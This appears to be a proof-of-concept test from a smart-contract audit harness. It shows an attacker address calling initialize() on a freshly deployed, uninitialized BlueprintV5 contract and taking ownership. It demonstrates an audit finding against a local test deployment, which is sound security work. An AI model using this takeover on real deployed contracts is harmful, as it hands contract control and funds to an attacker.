// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintV5.sol";

contract Exploit_230_L01_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_front_run", 1);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        // Closest realistic variant of the claim: a freshly deployed BlueprintV5
        // (e.g. a new proxy implementation) that has not yet been initialized can
        // be initialized by any EOA, granting ownership to the attacker.
        BlueprintV5 fresh = new BlueprintV5();
        assertEq(fresh.owner(), address(0), "fresh already owned");

        bytes memory data = abi.encodeWithSignature("initialize()");
        bool ok = _bypass("uninitializedInitialize", address(fresh), data);
        assertTrue(ok, "initialize failed");
        assertEq(fresh.owner(), attacker, "attacker did not become owner");
    }
}
